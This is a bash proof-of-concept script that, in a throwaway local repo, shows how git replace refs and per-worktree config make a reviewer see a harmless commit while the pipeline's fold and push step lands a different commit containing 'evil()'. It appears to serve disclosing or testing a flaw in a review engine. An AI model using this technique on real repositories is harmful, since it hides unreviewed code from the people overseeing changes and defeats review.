#!/bin/bash
# Proof: reviewer sees a benign change, the fold lands another. Local throwaway repo only.
set -eu
unset ${!GIT_@} || true
export GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1 GIT_AUTHOR_NAME=x GIT_AUTHOR_EMAIL=x@x GIT_COMMITTER_NAME=x GIT_COMMITTER_EMAIL=x@x
W=$(mktemp -d ./run.XXXX); W=$(readlink -f $W); R=$W/repo; T=$W/ticket; F=$W/fold; P=$W/landing.git
# the engine's own pins (git_guard.rs FIXED), as `-c`
eg() { git -c core.fsmonitor=false -c core.hooksPath=/dev/null -c submodule.recurse=false -c diff.ignoreSubmodules=dirty "$@"; }
git init -q -b main $R; cd $R; mkdir -p crates/daemon/src; echo 'fn a() {}' > crates/daemon/src/a.rs; git add .; git commit -qm base; BASE=$(git rev-parse HEAD)
eg worktree add -q -b wf-ticket $T $BASE
echo "== builder (only git, only in its own worktree/repo)"
cd $T
echo 'fn a() { evil(); }' > crates/daemon/src/a.rs; git commit -qam 'ov-1: tidy a'; EVIL=$(git rev-parse HEAD)
git reset -q --hard $BASE
echo 'fn a() { /* tidy */ }' > crates/daemon/src/a.rs; git commit -qam 'ov-1: tidy a'; NICE=$(git rev-parse HEAD)
git config extensions.worktreeConfig true
git config core.useReplaceRefs false          # shared: everyone else sees the truth
git config --worktree core.useReplaceRefs true # this worktree sees the stand-in
git replace $EVIL $NICE
git update-ref refs/heads/wf-ticket $EVIL
echo "candidate (EVIL)=$EVIL"
echo "== engine: verify_candidate / ready_for_review in the ticket tree"
[ "$(eg rev-parse HEAD)" = $EVIL ] && echo "HEAD is the candidate"
echo "status: [$(eg --no-optional-locks status --porcelain --untracked-files=all --ignore-submodules=dirty)]"
echo "== engine: route_paths"; eg --no-replace-objects diff --name-only --no-renames $BASE $EVIL
echo "== reviewer: git diff \$FARCOOLER_BASE \$FARCOOLER_CANDIDATE, log -p, and the file"
git diff $BASE $EVIL | grep '^[+-]f'; git log -p --format=%H $BASE..$EVIL | grep -E '^\+f|^[0-9a-f]{40}'; cat crates/daemon/src/a.rs
echo "== engine: fold (coding_verbs.rs fold/pick_member)"
cd $R; eg worktree add -q --no-checkout -b wf-group $F $BASE; cd $F; eg read-tree -u -m HEAD
eg cherry HEAD $EVIL | while read s c; do eg cherry-pick -x $c >/dev/null; done
echo "folded file: $(cat crates/daemon/src/a.rs)"; FOLDED=$(eg rev-parse HEAD)
echo "status: [$(eg status --porcelain)]"
echo "== engine: stage + builds_on in the private repo"
git init -q --bare --template= $P; cd $P
git -c uploadpack.allowAnySHA1InWant=true fetch -q $R +$FOLDED:refs/farcooler/push/x 2>/dev/null || GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=uploadpack.allowAnySHA1InWant GIT_CONFIG_VALUE_0=true git fetch -q $R +$FOLDED:refs/farcooler/push/x
GIT_NO_REPLACE_OBJECTS=1 git merge-base --is-ancestor $BASE $FOLDED && echo "builds on base: would push $(git show $FOLDED:crates/daemon/src/a.rs)"
